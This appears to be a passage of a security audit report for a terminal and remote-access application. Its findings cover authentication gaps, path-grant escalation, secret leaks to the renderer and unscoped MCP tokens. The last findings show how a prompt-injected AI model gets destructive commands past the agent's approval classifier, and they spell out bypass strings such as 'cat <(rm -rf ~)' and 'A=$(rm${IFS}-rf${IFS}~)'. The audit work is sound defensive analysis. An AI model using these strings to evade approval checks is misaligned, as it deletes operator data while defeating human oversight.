- **到达路径**：the worker starts (app_service_options_server.go:38 installs only the MethodFilter) -> BuildServerOptions leaves WAILS_SERVER_HOST unset, so the Wails server binds 0.0.0.0:8080 (server_web_extension.go:216) -> the Wails binding surface has no credential of its own; the only token in the tree guards /api/web (server_web_extension.go:255) and the only session token is minted by the gateway (cmd/uniterm-gateway/main.go:1189) -> every always-allowed method (tenantFiles, tenantStore, remote) is callable by name
- **缺失的控制**：No authentication of binding callers in the server build: the method policy authorises method names but identifies nobody, and the worker trusts its network position instead
- **影响**：An unauthenticated caller reads the tenant's confined files and store, and can open sessions to saved hosts with stored credentials (A9/A1/A3) whenever the worker is reachable, which is the whole surface the gateway was meant to mediate
- **前置条件**：The worker runs without the gateway, or WAILS_SERVER_HOST is overridden so BuildServerOptions' 0.0.0.0 default applies; the shipped docker entrypoint instead spawns the gateway and pins the worker to 127.0.0.1.
- **影响面**：own
- **修复方向**：Require a per-worker bearer token (the existing UNITERM_WORKER_TOKEN, or a dedicated binding token) on the Wails binding channel as well, fail closed when it is unset, and default WAILS_SERVER_HOST to 127.0.0.1.
- **核查理由**：appServiceOptions installs only the MethodFilter and the repository contains no caller authentication for the binding surface, so the worker's protection is purely who can reach it, while BuildServerOptions defaults the listen host to 0.0.0.0 when WAILS_SERVER_HOST is unset.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-f739ddf6b6"></a>
#### X-f739ddf6b6 Local-service bindings serve a renderer-chosen rootDir with no server-mode tenant confinement

- **等级**：中（`medium`） · **置信**：medium · **类别**：`missing-tenant-path-confinement` · **来源步骤**：entry-point pass
- **位置**：`app_tools.go:446`
- **二次核查**：已确认 · 证据 app_tools.go:445-455 (requireDirGrant only, no confineLocalPath); grant widened at app.go:2884 and file_grants.go:148; sibling confinement at app_confine.go:52 and backend/serverpolicy/confine.go:50;
- **攻击者**：a tenant client of the -tags server build (P8) calling the binding directly, or a compromised renderer (P3/P4-driven XSS) in the desktop build
- **到达路径**：rootDir argument of StartHTTPServer (app_tools.go:445) -> the only gate is requireDirGrant (app_tools.go:446, file_grants.go:148), whose process-global grant set the renderer can widen: SaveSettings persists Terminal.ZmodemDownloadDir with no root check (app.go:2850) and LoadSettings re-grants the persisted value including a filesystem root (app.go:2884) -> rootDir reaches localsrv.StartHTTPServer unconfined (no a.confineLocalPath call in app_tools.go:445-455 or in backend/localsrv at all), unlike the sibling directory bindings -> backend/localsrv/http.go:310-312 listens on listenAddr(cfg.Port) (every interface) and serves whatever path is asked under that root (backend/localsrv/http.go:245-307). Same shape in StartTFTPServer (app_tools.go:459), StartSSHServer (app_tools.go:474), StartFTPServer (app_tools.go:489) and StartS3Server (app_tools.go:532). The one inferred step: that another tenant's client can reach the published port on the worker's network.
- **缺失的控制**：the tenant path confinement that every other directory-taking binding applies — a.confineLocalPath -> serverpolicy.ConfineLocalPath against tenantLocalRoots (app_confine.go:52, backend/serverpolicy/confine.go:50), used by EnableSessionOutputLog (app_terminal.go:1494-1519) and SetDefaultSessionLogDir right next to these bindings; plus the isLocalRootDir refusal that OpenDirectoryDialog applies (app.go:3243). The project's own invariant forbids this: S13-I2 / G7 in THREAT-MODEL.md:201, W11 at THREAT-MODEL.md:45.
- **影响**：the published root is not the tenant's own directory: one tenant can expose another tenant's home, the shared data directory, or (with a widened grant) the whole worker filesystem read/write on every interface for the lifetime of the server, so LAN peers and other tenants read data that the method policy and the confinement deny them; in the desktop build the same call turns a renderer compromise into a network-readable copy of the operator's disk.
- **前置条件**：The operator enabled the localServices group in UNITERM_SERVER_POLICY with iAcceptRisk:true (denied by default), and the client widened the grant with SaveSettings followed by LoadSettings.
- **影响面**：other-tenants
- **修复方向**：in each Start*Server binding take the confined path before use — `rootDir, err = a.confineLocalPath(rootDir)` after requireDirGrant, exactly as EnableSessionOutputLog does — and refuse a root for which isLocalRootDir(rootDir) is true.
- **核查理由**：StartHTTPServer, StartTFTPServer, StartSSHServer, StartFTPServer and StartS3Server gate only on requireDirGrant and contain no a.confineLocalPath call, unlike every other directory-taking binding, while SaveSettings/LoadSettings let the caller add any directory (including a filesystem root) to that grant set; the missing confinement is therefore reachable whenever the operator opts into the localServices group.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="f-cbc603d84a"></a>
#### F-cbc603d84a redactConnections leaves TOTP seeds and post-login scripts in every connection listing sent to the renderer

- **等级**：中（`medium`） · **置信**：high · **类别**：`sensitive-data-exposure` · **来源步骤**：unit review
- **位置**：`app.go:1401`
- **二次核查**：已确认 · 证据 app.go:1389-1409 (rc.Password = "" at app.go:1401); backend/store/filestore.go:51-58,61,65; backend/store/connection_store.go Load
- **攻击者**：Any script that runs in the webview (content from a hostile terminal, model output, or an opened file, per S11), and in the server variant any authenticated client allowed the tenantStore group, which includes LoadConnections.
- **到达路径**：the secret manifest declares `connections.*.totpSecret` and `connections.*.postLoginScript` as secret fields (backend/store/filestore.go:61,65) -> ConnectionStore.Load decrypts them into the plaintext config (session.go:111 `TOTPSecret`) -> redactConnections copies the whole ConnectionConfig and blanks only password, keyContent, tunnelSSHPassword, sentinelPassword and k8sConfigInline (app.go:1401-1405) -> LoadConnections returns the struct (app.go:1529) and saveAndEmitConnections emits it on `store:connections:changed` (app.go:1513).
- **缺失的控制**：The blanking list was never extended to the two manifest-declared secret fields that were added later: there is no presence flag and no per-id resolve for `totpSecret` (ConnectionSecret at app.go:1375 has no TOTP field either).
- **影响**：Every saved host's TOTP seed and any credential embedded in a post-login script crosses into the untrusted renderer on each listing and each save, so a script in the webview can generate valid second-factor codes for the operator's bastion hosts indefinitely (A1, A3).
- **前置条件**：Script execution in the webview (an XSS the CSP/sanitizer is meant to stop) and at least one saved connection with a TOTP seed or a post-login script.
- **影响面**：own
- **修复方向**：Blank `TOTPSecret` (and `PostLoginScript`) in redactConnections, add `HasTOTPSecret`/`HasPostLoginScript` flags, restore them in restoreRedactedSecrets, and expose the value per connection through ResolveConnectionSecret for the one dialog that shows it.
- **核查理由**：redactConnections blanks only password, keyContent, tunnelSSHPassword, sentinelPassword and k8sConfigInline, while totpSecret and postLoginScript are declared secret fields in the store manifest and are decrypted into the struct by ConnectionStore.Load, so both cross into the renderer through LoadConnections and the store:connections:changed emit; the gain over the attacker's existing powers is limited to those two fields because the other secrets are already served by ResolveConnectionSecret.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-e5a605efa7"></a>
#### X-e5a605efa7 Save round-trip restores a stored key passphrase into the password slot after an auth-type switch, and password auth then transmits it to the server

- **等级**：中（`medium`） · **置信**：high · **类别**：`credential-slot-crossover` · **来源步骤**：lifecycle pass
- **位置**：`app.go:1432`
- **二次核查**：已确认 · 证据 app.go:1432 (unguarded restore) against app.go:1490 (the same-auth-type guard); frontend/src/components/ConnectionForm.vue:1859 clears password but not hasPassword
- **攻击者**：The remote SSH host a connection points at (P1, hostile or compromised), which receives the operator's private-key passphrase as a login attempt on the next connect.
- **到达路径**：connection stored with authType key/keyText and Password = the private-key passphrase (backend/session/ssh_auth.go:137,153 use it as the key passphrase) → operator opens the edit form and switches authType to password, leaving the password input blank; the form was hydrated with the redacted record including hasPassword (frontend/src/components/ConnectionForm.vue:1695) and normalizes to `{...form}`, so the flag is sent with password:'' (ConnectionForm.vue:2168, 2388) → SaveConnections (app.go:1522) → restoreRedactedSecrets restores prev.Password for the new authType (app.go:1432-1433) → CreateSession → makeSSHAuthMethodsForAttempt case "password" → ssh.Password(config.Password) (backend/session/ssh_auth.go:26-29) → remote host
- **缺失的控制**：The auth-type guard the same file states as an invariant — "only same-auth-type secrets transfer, so a stored login password never lands in a passphrase slot (and vice versa)" (app.go:1476-1490, enforced in fillStoredSecrets at app.go:1490-1502) — is absent from restoreRedactedSecrets at app.go:1432. The sibling frontend clears the presence flags when authType changes (frontend/src/components/IdentityEditDialog.vue:216-218, with the comment "a login password must not become a key passphrase"); ConnectionForm.vue has no such reset, and ConnectionConfig.KeyContent is restored with the same missing guard at app.go:1435.
- **影响**：The secret that protects the operator's private key is stored as the SSH login password of that connection and sent to the remote host on every later connect, so a hostile or compromised host learns it; it is then usable against the key file and against any host where the passphrase was reused. In the other direction the login password is written into the key-passphrase slot and the encrypted key stops decrypting.
- **前置条件**：the operator switches a key/keyText connection to the password auth type, leaves the password field blank (the authType watcher blanks it but keeps hasPassword=true) and saves
- **影响面**：own
- **修复方向**：Give both restores in restoreRedactedSecrets the same rule as fillStoredSecrets: restore Password only when the stored entry has the same AuthType, and restore KeyContent only when the incoming authType is keyText; or reset the presence flags in ConnectionForm on an auth-type switch as IdentityEditDialog already does.
- **核查理由**：restoreRedactedSecrets restores prev.Password whenever hasPassword is set, without the same-auth-type guard that fillStoredSecrets documents and enforces, and makeSSHAuthMethodsForAttempt then sends that value as the login password.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-1b5fc9825a"></a>
#### X-1b5fc9825a Android frame bridge calls LoadTunnels, which returns the plaintext upstream-proxy and SOCKS passwords of every saved tunnel

- **等级**：中（`medium`） · **置信**：medium · **类别**：`sensitive-data-exposure` · **来源步骤**：chain step
- **位置**：`app.go:1991`
- **二次核查**：已确认 · 证据 app.go:1991; backend/store/filestore.go:77; sibling redaction at app.go:1529 and app.go:1759
- **成立条件（conditional）**：The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1).
- **攻击者**：Script running in a foreign-origin frame of the Android WebView, subscribing to store:tunnels:changed or calling LoadTunnels through the bridge and reading the payload.
- **到达路径**：link 1 F-d59378343d (MainActivity.java:301; a frame can call wails.invoke and receive every Wails event payload) -> link 2 F-cbe58ad6a9 (app.go:1991 returns a.tunnelStore.Load() raw, whose tunnels.*.upstream.pass and tunnels.*.socksPass the store decrypts at rest; SaveTunnels re-emits the same decrypted payload on store:tunnels:changed at app.go:1960) -> result: the plaintext proxy and SOCKS credentials of every saved tunnel reach the hostile page.
- **缺失的控制**：No redacted tunnel shape and no presence flags, although the sibling listings LoadConnections (app.go:1529), LoadIdentities and LoadProxies blank their secret fields, and there is no per-id tunnel secret resolver; at link 1 the bridge has no frame scope.
- **影响**：Durable network credentials leave the app: a proxy or SOCKS password the attacker can reuse from anywhere and after the app is gone, which the bridge alone does not give, because StartTunnel uses the stored password server-side and never reveals it.
- **前置条件**：The operator opens an attacker-controlled page in the embedded browser tab; at least one saved tunnel with upstream or SOCKS credentials.
- **影响面**：own
- **修复方向**：Return a RedactedTunnel with HasUpstreamPass/HasSocksPass flags from LoadTunnels and from the store:tunnels:changed emit, restoring the blanked values in SaveTunnels, as redactConnections does for connections; plus the origin scope on the bridge at MainActivity.java:301.
- **核查理由**：The tunnel listing is the one store listing with no redacted shape although the sibling LoadProxies/LoadConnections blank the same kind of field, so the frame gains a durable network credential the bridge alone does not reveal (StartTunnel never returns it); the gain is one credential of the operator's own, hence medium, and the plaintext round-trip is only a save-preservation convenience documented in backend/store/tunnel_store_test.go:11-14, not a security decision.
- **同一缺陷的其它位置**：`X-1b5fc9825a (chain step)`
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-0eb4518add"></a>
#### X-0eb4518add Renderer-chosen settings directory is re-granted to every file binding on the next LoadSettings

- **等级**：中（`medium`） · **置信**：high · **类别**：`trust-boundary-widening` · **来源步骤**：cross-unit pass
- **位置**：`app.go:2884`
- **二次核查**：已确认 · 证据 app.go:2884-2885; app.go:2845-2853; app.go:3243; file_grants.go:115
- **攻击者**：A compromised renderer or a server-variant client (P1/P8) that can call two bound methods; it controls terminal.zmodemDownloadDir / terminal.sessionLogDir.
- **到达路径**：SaveSettings(settings) persists the renderer-supplied Terminal.ZmodemDownloadDir/SessionLogDir to disk with no validation (app.go:2839-2853) -> LoadSettings reads the same file and calls fileGrants.addDir on those values (app.go:2877-2886) -> pathGrantSet.allows treats every path under a granted directory as selected (file_grants.go:61-81) -> ReadFileBase64 / WriteFileBase64 / SftpGet / SftpPut now accept any path the app's user can reach.
- **缺失的控制**：No re-validation of a persisted directory when it is granted, although the same value is also written through the untrusted SaveSettings binding; the comment at app.go:2845-2849 states the trust decision but the LoadSettings grant path (app.go:2884) undoes it.
- **影响**：The caller reads and overwrites arbitrary files with the application's privileges (SSH keys, the vault files, other tenants' data in the server build), defeating invariant G2 on the next settings load or app start.
- **前置条件**：Script execution in the webview plus two binding calls (or a settings.json written by a sync pull and one startup); this duplicates X-12c4c50c90.
- **影响面**：own
- **修复方向**：Apply the same checks as OpenDirectoryDialog when granting a persisted directory (reject filesystem roots via isLocalRootDir and require an exact grant obtained through the dialog in this process), or stop granting on load and make the bindings require a fresh dialog pick.
- **核查理由**：LoadSettings grants the persisted directory without the isLocalRootDir check OpenDirectoryDialog applies, although the same field is written straight through SaveSettings — the written justification ('only ever written through EnableSessionOutputLog') is false and the two-call chain defeats the F-04 refusal of a filesystem root.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-12c4c50c90"></a>
#### X-12c4c50c90 SaveSettings then LoadSettings turns a renderer-chosen directory (a filesystem root included) into a grant for every raw file binding

- **等级**：中（`medium`） · **置信**：high · **类别**：`path-grant-escalation` · **来源步骤**：cross-unit pass
- **位置**：`app.go:2884`
- **二次核查**：已确认 · 证据 app.go:2884-2885; app.go:637; app.go:3243; file_grants.go:115; app_terminal.go:891-898
- **攻击者**：a party with script execution in the webview (XSS in rendered content or a compromised frontend), sending binding arguments it controls
- **到达路径**：SaveSettings persists Terminal.ZmodemDownloadDir/SessionLogDir exactly as passed with no validation (app.go:2837-2853, backend/store/settings_store.go:429) -> the same renderer calls LoadSettings (app.go:2873) -> fileGrants.addDir(persisted value) with no isLocalRootDir and no dialog provenance (app.go:2884-2885) -> the startup path grants the on-disk value the same way (app.go:637), so the widening also survives from a synced or externally written settings.json -> ReadFileBase64/WriteFileBase64/SftpLocalPutContent now accept any path because fileGrants.allows matches lexically under the new root (file_grants.go:64-77, app_terminal.go:891-898)
- **缺失的控制**：the isLocalRootDir and dialog-provenance check that OpenDirectoryDialog applies (app.go:3241) is not applied to the persisted, renderer-writable value before it is granted; grants are also never revoked when the setting changes
- **影响**：a compromised renderer escalates from the dialog-picked directories it was given to whole-disk read, write and delete as the operator (ssh keys, shell startup files, the app data directory), permanently defeating the F-04 refusal to grant a filesystem root; it is a defence-in-depth control rather than the only route to local code execution, because the desktop build also lets the webview start a local shell session (app_terminal.go:43-52)
- **前置条件**：Script execution in the webview and two binding calls; the defence-in-depth value is reduced because the same party can already run commands through a local session on desktop. This is the same defect as X-0eb4518add.
- **影响面**：own
- **修复方向**：in LoadSettings and the startup grant, refuse a value that isLocalRootDir or that is not also granted through requireDirGrant, and drop the grant for a directory when the setting changes
- **核查理由**：LoadSettings grants the persisted zmodem/session-log directory without isLocalRootDir or dialog provenance while SaveSettings persists the same field unvalidated, so the grant the dialog layer refuses is available in two calls and the startup path (app.go:637) makes an externally written settings.json sticky.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-19adcb8c7d"></a>
#### X-19adcb8c7d MCP token scope is never written, so every token minted by the app carries full exec and files capability

- **等级**：低（`low`） · **置信**：high · **类别**：`capability-scope-unassignable` · **来源步骤**：lifecycle pass
- **位置**：`app_mcp.go:199`
- **二次核查**：已确认 · 证据 app_mcp.go:193 (GenerateMCPToken), app_mcp.go:244 (scope only inherited), backend/ai/mcp/server.go:430 ("" = full access)
- **攻击者**：An external MCP agent (threat-model principal P7) holding a token the operator minted for a narrower purpose — e.g. a documentation or analysis agent the operator believes is read-only. It controls the tool name and every tool argument.
- **到达路径**：operator mints a token -> GenerateMCPToken records MCPTokenRecord{Name, Hash} with no Scope (app_mcp.go:193-199) -> mcpSaveToken appends it unchanged, carrying a scope only when a record of the same name already exists (app_mcp.go:244-249) -> mcpLoadTokens/mcpResolveToken publish Scope "" for that hash (app_mcp.go:312) -> authMiddleware stores scope "" in the request context (backend/ai/mcp/server.go:576) -> scopeAllows returns true for the empty scope before any class is compared (backend/ai/mcp/server.go:430) -> requireScope therefore passes for every class (backend/ai/mcp/server.go:420) -> exec_command / uniterm_exec reaches MCPExec on the saved connection (backend/ai/mcp/tools.go:53, backend/ai/mcp/tools_job.go:239) and runs an arbitrary command.
- **缺失的控制**：A scope value on a newly created token. GenerateMCPToken takes only a name (app_mcp.go:193), ListMCPTokens returns only names (app_mcp.go:221-232), and no binding writes MCPTokenRecord.Scope, so the capability-class check in requireScope is a no-op for every token the application itself creates; the only way to obtain a restricted token is to hand-edit mcp.json, which no UI or guide describes.
- **影响**：An agent the operator intended to restrict to discovery or file work gets the full control plane of the app on the operator's own machine: arbitrary command execution on every saved connection with the app-held credentials, uploads and downloads through the companion transfer session, and keystrokes into the operator's live terminals. The security documentation tells the operator to rely on exactly this control, so the promise of least privilege is silently absent.
- **前置条件**：The operator must have wanted a least-privilege token (the app gives no UI or binding to create one) and must have started the MCP endpoint and handed the token to the agent; a hand-edited mcp.json scope is the only workaround and no guide describes it.
- **影响面**：own
- **修复方向**：Add the class to the creation path and persist it: GenerateMCPToken(name, scope string) validating against exec / files / readonly / full and setting MCPTokenRecord.Scope (app_mcp.go:193-200), expose the chosen class in the token dialog and in ListMCPTokens, and keep the empty value as a read-only legacy form for records already on disk.
- **核查理由**：GenerateMCPToken takes only a name and mcpSaveToken carries a scope over only when a record of the same name already exists, so no binding or UI ever writes MCPTokenRecord.Scope; SECURITY.md:69/80 advertises "optional scopes" and recommends "issue scope-restricted tokens", a mitigation the app cannot deliver.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-cf669ff108"></a>
#### X-cf669ff108 RDP clipboard file push has no aggregate size cap, so a hostile session fills the local disk

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：cross-unit pass
- **位置**：`app_remote_desktop.go:151`
- **二次核查**：已确认 · 证据 app_remote_desktop.go:144-170,172-200,222-241; frontend/src/components/RDPTabContent.vue:551-559; frontend/src/utils/rdpFileTransfer.ts:115-145
- **攻击者**：A hostile or compromised RDP server (a peer the operator connected to) that publishes a clipboard file group and then serves the bytes it declared.
- **到达路径**：server FileGroupDescriptor/files_available_callback -> RDPTabContent.vue:554-559 (no operator action) -> RdpClipboardSync.receiveFiles (frontend/src/utils/rdpClipboard.ts:176-183) -> RdpFileTransfer.downloadFiles (frontend/src/utils/rdpFileTransfer.ts:115-145) -> ClipboardBeginFileTransfer (app_remote_desktop.go:144-170) creates one temp file per entry using the server-declared Size -> ClipboardWriteFileChunk (app_remote_desktop.go:172-200) accepts bytes up to that size -> finishClipboardTransfer keeps the files in the OS temp directory (app_remote_desktop.go:236-241).
- **缺失的控制**：No cap on the declared total of a transfer (and no cap on bytes actually written): the code bounds only the file count (10000, line 147) and one chunk (8 MiB, line 182), while the per-file Size is accepted up to 2^53.
- **影响**：The remote party writes attacker-chosen files and unbounded bytes into the operator's temp directory without any local action, filling the disk and leaving content behind for a later paste.
- **前置条件**：An RDP session to a hostile/compromised server with clipboard file transfer negotiated; no operator action is needed once connected.
- **影响面**：own
- **修复方向**：Reject a file group whose declared total exceeds a small quota, stop the transfer after a fixed number of bytes written, and ask the operator before accepting a remote-initiated file group.
- **核查理由**：ClipboardBeginFileTransfer bounds only the file count (10000) and rejects a per-file size above 2^53, ClipboardWriteFileChunk bounds only one 8 MiB chunk, and finishClipboardTransfer keeps the files, so the declared total of a transfer is never capped on a path the map's files_available_callback drives automatically.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-bc81d00b30"></a>
#### X-bc81d00b30 Session-log directory is created world-traversable and never tightened, so log file names leak connection and host names to other local users

- **等级**：低（`low`） · **置信**：high · **类别**：`insecure-permission-on-derived-artifact` · **来源步骤**：lifecycle pass
- **位置**：`app_terminal.go:1628`
- **二次核查**：已确认 · 证据 app_terminal.go:1628 (MkdirAll 0o755); backend/session/output_log.go:472 (0o700 ignored when the dir exists); backend/session/output_log_paths.go:10 (filename built from connection name, host and time
- **攻击者**：An unprivileged local process or another local OS user on the operator's machine (P6), who only needs read/execute on the home directory
- **到达路径**：operator opens the log menu with no active log -> frontend useOutputLog.openLogDir -> App.OpenSessionLogDir creates the effective log dir with os.MkdirAll(dir, 0o755) (app_terminal.go:1628) -> a later OutputLogger.Enable calls mkdirAll(dir, 0o700) on the same existing path (output_log.go:472), which never changes the mode of an existing directory -> log files are named from the connection name and host <connection>_<host>_<YYYYMMDD>_<hhmm>.log (output_log_paths.go:10, formatLogFilename) -> any local user lists the directory and learns which hosts and connections the operator uses and when
- **缺失的控制**：The log directory is never chmod-ed to 0700, unlike the recorder directory which does os.Chmod(baseDir, 0o700) for exactly this reason (recorder.go:99-102), and one creation path asks for 0755 outright
- **影响**：Disclosure of the operator's infrastructure metadata (connection names, host names, protocol and times) to another local principal; the log file contents stay protected by the 0600 file mode, so no typed secret is exposed
- **前置条件**：the operator opens the log directory menu before a log exists there (creating it 0755) and later enables logging into the same directory
- **影响面**：own
- **修复方向**：Create the directory 0o700 in OpenSessionLogDir (app_terminal.go:1628) and, after mkdirAll in OutputLogger.Enable (output_log.go:472), os.Chmod(dir, 0o700) so an existing or previously 0755 directory is tightened the way recorder.recordsDir already does
- **核查理由**：OpenSessionLogDir creates the effective log directory with os.MkdirAll(dir, 0o755) and nothing ever changes its mode, while OutputLogger.Enable's 0o700 has no effect on an existing directory (the recorder chmods for exactly this reason); only metadata leaks, since the files stay 0600.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

<a id="x-42fa1440c1"></a>
#### X-42fa1440c1 TestConnection reads a renderer-named kubeconfig from an ungranted local path, unlike K8sListContexts/K8sConnect

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-path-grant` · **来源步骤**：lifecycle pass
- **位置**：`app.go:4531`
- **二次核查**：已确认 · 证据 app.go:4523-4531 (path taken from config.K8sConfigPath with no grant); app_container.go:194-207 (readKubeconfigSource -> os.ReadFile); app_container.go:24,42 (the grant the other callers apply)
- **攻击者**：The renderer, through the ConnectionConfig argument of the TestConnection binding.
- **到达路径**：TestConnection(config) (app.go:4396) -> case "k8s" (app.go:4422) -> testK8sConnection (app.go:4423) -> source = config.K8sConfigPath (app.go:4531) -> readKubeconfigSource (app_container.go:194) -> confineLocalPath returns the path unchanged on desktop (app_confine.go:52-56) -> os.ReadFile of the renderer-named path (app_container.go:206). The same read in K8sListContexts/K8sConnect is preceded by grantKubeconfigPath (app_container.go:24, app_container.go:42); this path is not.
- **缺失的控制**：requireFileGrant (or grantKubeconfigPath) before the kubeconfig file read; testK8sConnection is the one consumer of readKubeconfigSource that never checks whether the operator selected the path.
- **影响**：A compromised renderer reads any file the process can read. Content does not come back, but the reply is an existence/permission and kubeconfig-shape oracle, and for any file on disk that parses as a kubeconfig the probe answers with the apiserver endpoint and version, so a kubeconfig of another account or of another user on the same machine becomes a usable cluster target (A2 confidentiality, A3 reachability).
- **前置条件**：the renderer is compromised and the target file is readable by the backend process
- **影响面**：own
- **修复方向**：Add the same gate to the file-source branch of testK8sConnection: call a.grantKubeconfigPath(config.K8sConfigPath) (or requireFileGrant(expandHomePath(path))) before readKubeconfigSource, exactly as K8sListContexts does.
- **核查理由**：testK8sConnection is the one consumer of readKubeconfigSource that never calls grantKubeconfigPath, so a renderer-named path crosses the S4-I3 / G2 grant boundary; file content is not returned, so the gain is an oracle plus a limited reachability probe.
- **修复后验证**：`go test .`；并确认 §0.2 对应加固未被削弱。

### 模块：frontend/services（18 条）

<a id="x-bbe895fbef"></a>
#### X-bbe895fbef Process substitution in a read-graded command is never classified, so the embedded command runs with no approval dialog

- **等级**：高（`high`） · **置信**：high · **类别**：`approval-bypass` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/services/agent.ts:329`
- **二次核查**：已确认 · 证据 frontend/src/services/agent.ts:329-336, :482-520, :650-655; backend/ai/mcp/risk.go:469-490
- **攻击者**：P3, the configured AI model provider or a prompt-injected model, choosing the `command` argument of execute_command / start_command.
- **到达路径**：command "cat <(rm -rf ~)" -> classifyCommand splits on ; | & and newline only (agent.ts:156), leaving one segment -> classifySegment (agent.ts:482) -> nestedSnippets/substitutions extract only $( ) and backticks (agent.ts:329, :364) -> head `cat` is in READ_HEADS and carries no unsafe option -> grade read -> shouldConfirm returns false in confirm_write and confirm_dangerous (agent.ts:650) -> the branch writes the raw string to the PTY through the executeCommand/startCommand binding.
- **缺失的控制**：Extraction of `<(` and `>(` bodies (and their `$(...)` inner text) so a nested command is classified instead of being treated as an argument of the read head; the Go mirror has the same hole.
- **影响**：An arbitrary command runs in the focused session with the operator's authority while the visible command is a harmless read, in the default confirmation mode.
- **前置条件**：The default execution policy confirm_write (or confirm_dangerous), a target shell that supports process substitution (bash/zsh), and an operator using the AI panel with a configured provider.
- **影响面**：own
- **修复方向**：Extend substitutions() to scan `<(` / `>(` with the same depth matching it already uses for `$(`, and mirror the change in readOnlyHeads' companion parser in backend/ai/mcp/risk.go.
- **核查理由**：splitSegments leaves 'cat <(rm -rf ~)' as one segment and substitutions() extracts only $( ) and backticks, so head 'cat' stays in READ_HEADS with no unsafe option, the grade stays read and shouldConfirm returns false; the Go mirror in backend/ai/mcp/risk.go:472 has the same gap.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-d5876fc4b9"></a>
#### F-d5876fc4b9 Risk classifier grades an assignment-headed command substitution as read, so a destructive command skips the approval dialog

- **等级**：高（`high`） · **置信**：high · **类别**：`approval-bypass` · **来源步骤**：unit review
- **位置**：`frontend/src/services/agent.ts:493`
- **二次核查**：已确认 · 证据 frontend/src/services/agent.ts:493, :500-508, :536-548, :612-624, :654, :1504; frontend/src/services/terminalAgent.ts executeCommand
- **攻击者**：P3 (the configured AI provider, or a prompt-injected model driven by terminal output / skill text): it chooses the `command` argument of an `execute_command` or `start_command` tool call.
- **到达路径**：model tool_use input.command is graded by getRisk (agent.ts:614) -> classifyCommand (agent.ts:142) -> splitSegments keeps `A=$(rm${IFS}-rf${IFS}~)` in one segment because it holds no `;`, newline, `|` or `&` (agent.ts:161) -> classifySegment returns 'read' at agent.ts:493, because the one remaining token contains '=' and passes isAssignmentToken (agent.ts:251) before the hardNestedSnippets / nestedSnippets checks at agent.ts:500-508 and before the default-closed rule at agent.ts:536-548 -> getRisk returns 'read' (agent.ts:612-624) -> shouldConfirm returns false under the default confirm_write mode (agent.ts:654) -> the unconfirmed branch calls executeCommand (agent.ts:1504), which types the string into the live terminal (terminalAgent.ts:171).
- **缺失的控制**：The early return at agent.ts:493 answers 'read' for any segment whose head is an env-assignment token without first classifying the command substitutions and backticks inside that segment (agent.ts:500-508) and without applying the documented default-closed rule.
- **影响**：A destructive command such as `A=$(rm${IFS}-rf${IFS}~)` runs in the operator's shell with no confirmation dialog, both in the default confirm_write mode and in confirm_dangerous; the operator approves nothing while the model gets command execution with their credentials (W2). The risk grade computed here is the only gate on this path.
- **前置条件**：An agent session driving execute_command/start_command, the shipped default confirm_write (or confirm_dangerous) mode, a command that survives as a single whitespace-free assignment token (the ${IFS} form), and a shell that expands command substitution.
- **影响面**：own
- **修复方向**：Move the agent.ts:493 assignment check after the nested-snippet checks, or let it return 'read' only when the segment contains no `$(` , backtick or redirect and no further words follow.
- **核查理由**：classifySegment returns 'read' at agent.ts:493 for any segment whose head passes isAssignmentToken, before hardNestedSnippets/nestedSnippets and before the default-closed rule run, so `A=$(rm${IFS}-rf${IFS}~)` grades read, shouldConfirm returns false under confirm_write, and the unconfirmed branch calls executeCommand, which types the string into the live terminal; nothing else gates that path.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-0cc4b7894e"></a>
#### F-0cc4b7894e A carriage return is not a separator in the risk splitter, so a second command behind it is graded read

- **等级**：中（`medium`） · **置信**：medium · **类别**：`approval-bypass` · **来源步骤**：unit review
- **位置**：`frontend/src/services/agent.ts:161`
- **二次核查**：已确认 · 证据 frontend/src/services/agent.ts:161
- **成立条件（conditional）**：The session's terminal driver translates CR to NL (ICRNL, the default on Linux PTYs, and the ConPTY behaviour on Windows), so the text after the CR runs as a second command line.
- **攻击者**：P3 (AI provider or prompt-injected model) choosing the `command` argument of `execute_command` / `start_command`.
- **到达路径**：input.command `ls\rrm -rf ~` -> splitSegments splits on `;`, '\n', `|` and `&` only (agent.ts:161), so the whole string stays one segment -> split(/\s+/) makes the head `ls` (agent.ts:485), which is in READ_HEADS (agent.ts:441) and carries no unsafe read option (agent.ts:538-548) -> grade 'read' -> shouldConfirm false in confirm_write (agent.ts:654) -> executeCommand passes the raw string to StartForeground (terminalAgent.ts:171), which writes it unmodified into the PTY (app_mcp.go:1258, SendKey writes `data` verbatim at app_mcp.go:1519).
- **缺失的控制**：splitSegments does not treat CR as a line terminator, although the command text reaches the terminal byte-for-byte.
- **影响**：In confirm_write and confirm_dangerous modes the text after the CR is executed as a second shell line without any dialog, while the visible command is a harmless read.
- **前置条件**：confirm_write or confirm_dangerous in effect, and a PTY whose input processing maps CR to NL (the default ICRNL of a Linux PTY, which the finding's holds_if names).
- **影响面**：own
- **修复方向**：Add '\r' to the separator set at agent.ts:161 so both halves of the line are classified.
- **核查理由**：splitSegments (:161) splits only on ';', '\n', '|' and '&', so 'ls\rrm -rf ~' grades read and shouldConfirm returns false, and the job then writes the raw command plus a newline into the PTY (job.go:295 via app_mcp.go:1227), where ICRNL turns the CR into a second line terminator.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-78a7338e29"></a>
